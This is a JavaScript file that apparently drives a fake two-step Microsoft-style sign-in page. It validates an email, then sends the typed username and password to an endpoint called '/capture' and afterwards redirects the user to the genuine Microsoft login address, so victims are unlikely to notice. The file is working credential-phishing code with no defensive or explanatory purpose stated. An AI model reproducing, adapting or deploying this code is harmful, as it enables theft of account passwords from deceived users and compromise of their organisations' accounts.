const step1 = document.getElementById('step1');
const step2 = document.getElementById('step2');
const emailDisplay = document.getElementById('emailDisplay');
const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const emailError = document.getElementById('emailError');
const pwdError = document.getElementById('pwdError');
const signInBtn = document.getElementById('signInBtn');

document.getElementById('nextBtn').addEventListener('click', function () {
    var email = emailField.value.trim();
    if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email) && !/^\+?\d{6,}$/.test(email.replace(/\s/g, ''))) {
        emailError.style.display = 'block';
        emailField.focus();
        return;
    }
    emailError.style.display = 'none';
    emailDisplay.textContent = email;
    step1.style.display = 'none';
    step2.style.display = 'block';
    pwdError.style.display = 'none';
    setTimeout(function () { passwordField.focus(); }, 50);
});

emailField.addEventListener('keydown', function (e) {
    if (e.key === 'Enter') { e.preventDefault(); document.getElementById('nextBtn').click(); }
});

document.getElementById('backBtn').addEventListener('click', function (e) {
    e.preventDefault();
    step2.style.display = 'none';
    step1.style.display = 'block';
    passwordField.value = '';
    pwdError.style.display = 'none';
    setTimeout(function () { emailField.focus(); }, 50);
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value;
    var p = passwordField.value;
    signInBtn.disabled = true;
    signInBtn.textContent = 'Signing in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            pwdError.style.display = 'block';
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = 'Sign in';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://login.microsoftonline.com';
        }
    })
    .catch(function () { window.location.href = 'https://login.microsoftonline.com'; });
});

document.querySelectorAll('a[href="#"]').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
